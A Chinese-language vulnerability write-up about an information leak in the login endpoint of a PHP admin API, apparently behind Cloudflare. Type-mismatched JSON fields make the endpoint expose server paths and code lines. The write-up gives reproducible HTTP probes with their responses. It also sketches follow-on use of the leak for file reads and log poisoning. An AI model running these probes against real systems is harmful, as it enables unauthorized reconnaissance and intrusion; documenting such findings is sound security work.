# p1-admin / cc-admin-api 登录接口 TypeError → 绝对路径与控制器行号泄露

## 结论

`POST /api/system/login` 在处理入参时先做**强类型 VO setter 绑定**，再比对凭据。
只要把某个标量字段换成数组/数字，`Mine\Vo\UserServiceVo` 的 setter 就会抛未捕获
`TypeError`，异常处理中间件把 PHP 报错原文直接塞进 JSON 的 `message`，泄露：

| 泄露项 | 实例 |
|---|---|
| 后台部署绝对路径 | `/cc-admin-api/` |
| 命名空间 + VO 类 | `Mine\Vo\UserServiceVo` |
| 生成的容器代理控制器 | `/cc-admin-api/runtime/container/proxy/App_System_Controller_LoginController.proxy.php` |
| 精确代码行 | `line 67`（`setUsername`）、`line 69`（`setVerifyCode`） |
| 请求标识 | `requestId`（应用异常处理器生成，非 WAF 页） |

泄露的是**后台侧**（cc-admin-api）路径，不是账号侧（cc-account-api）。
不构成认证绕过：所有变体都在口令比对之前被拒。

## 前置条件

1. 目标可达（Cloudflare 前置）；无需任何账号 / Token / Cookie / 验证码。
2. 本机 DNS 若返回 fake-IP（198.18.x.x），必须：
   ```
   curl.exe --noproxy "*" --resolve <host>:443:<DoH 查到的真实 A>
   ```

## 复现

### 0) 基线：普通错误统一归一化，不泄露内部信息

```http
POST /api/system/login HTTP/1.1
Host: <p1-admin host>
Content-Type: application/json

{"username":"admin","password":"<任意错口令>","code":"000000"}
```

实测：`HTTP 200`，151B

```json
{"path":"/system/login","success":false,"message":"用户不存在或密码不正确","code":1010}
```

基线不过就不要往下走 —— 200/1010 说明该端点已对异常做统一捕获（或版本变更）。

### 1) 触发：`username` 由字符串改数组

```http
POST /api/system/login HTTP/1.1
Host: <p1-admin host>
Content-Type: application/json

{"username":["admin"],"password":"<任意错口令>","code":"000000"}
```

实测：`HTTP 500`，329B

```json
{"requestId":"a9e3239f-a2a6-4243-8ea5-1523fd5b9016","path":"/system/login","success":false,"code":500,
 "message":"Mine\\Vo\\UserServiceVo::setUsername(): Argument #1 ($username) must be of type string, array given, called in /cc-admin-api/runtime/container/proxy/App_System_Controller_LoginController.proxy.php on line 67"}
```

### 2) 第二处：`code` 由字符串改整数

```http
POST /api/system/login HTTP/1.1
Host: <p1-admin host>
Content-Type: application/json

{"username":"admin","password":"<任意错口令>","code":0}
```

实测：`HTTP 500`，331B，同一 `.proxy.php`，`setVerifyCode()`，`on line 69`。
说明该 500 由**控制器强类型 VO setter 稳定触发**，不是偶发。

### 3) 负控：password 字段类型不炸

```http
{"password":["admin123456"]}
```

实测：`HTTP 200`，158B，`code:1002`（密码最小长度）。
说明 password 走了另一条先校验的路径，500 只来自 VO setter，
且全部发生在鉴权之前。

## 判据

| 实验 | 期望 | 判定 |
|---|---|---|
| 正常类型 + 错口令 | 200 / 151B / code:1010 | 基线，接口存在 |
| username 传数组 | 500 + `setUsername()` + `/cc-admin-api/...proxy.php on line 67` | debug 开 + 绝对路径泄露 |
| code 传整数 | 500 + `setVerifyCode()` + `on line 69` | 同一机制可复现 |
| password 传数组 | 200 / 158B / code:1002 | 负控：非所有字段都炸 |
| 响应顶层 | 带 `requestId`、JSON 结构 | 应用异常处理器生成，非 WAF 页 |

## 失败时的常见原因

- **200 + 151B code1010**：字段被强制转型，或该版本已统一捕获异常。
- **200 + 158B code1002**：命中的是 password 长度校验（在 VO 绑定之前），换 `username` / `code` 再试。
- **404 / 405**：路径不是 `/api/system/login` 或方法不是 POST。
- **403 / 526 / 连接超时**：Cloudflare 拦截，或本地 fake-IP 未 `--resolve`。
- **返回 HTML 异常页**：版本更新后错误呈现格式变了，内容仍可读。

## 拿到之后怎么用（只读、无副作用）

1. `/cc-admin-api/` = 后台 docroot，`runtime/container/proxy/` = Webman 容器代理控制器目录
   → 可据此推测同目录其它 `Xxx.proxy.php`、日志目录 `runtime/log/`。
2. `Mine\Vo\*` 的 setter 名 = 入参名与类型；继续用「标量改数组/数字」可枚举其它
   action 的形参名/类型，为参数注入与文件读提供精确入口。
3. 绝对路径可用于后续任意文件读、日志投递、源码定位。
4. **不要**把该 500 当注入/越权成立证据；数据面成立要另拿 200 + 真实业务字段。

## 与同族条目的区别

| 项 | 本条（cc-admin-api） | 账号侧 cc-account-api 条目 |
|---|---|---|
| 入口 | `POST /api/system/login`（后台） | `/api/customer/*`、`/api/common/*` 等（账号） |
| 路径 | `/cc-admin-api/` | `/cc-account-api/` |
| 触发 | 登录 VO 强类型 setter（数组/数字） | 业务代码异常（非法 locale、传对象给 trim） |
| 响应 | JSON `{code:500,message:"..."}` | 200/500 的 HTML 异常页 + 完整栈 |
| 前置 | 无 | 需构造 sign（测试部署为空 body md5） |

两套代码、两个入口，勿混用。

## 脱敏说明

body 中的口令仅为探针用的**错误口令**，非真实凭据；未涉及账号、token 或私钥。
内部路径与行号是本漏洞的泄露内容，按原文保留以便对照。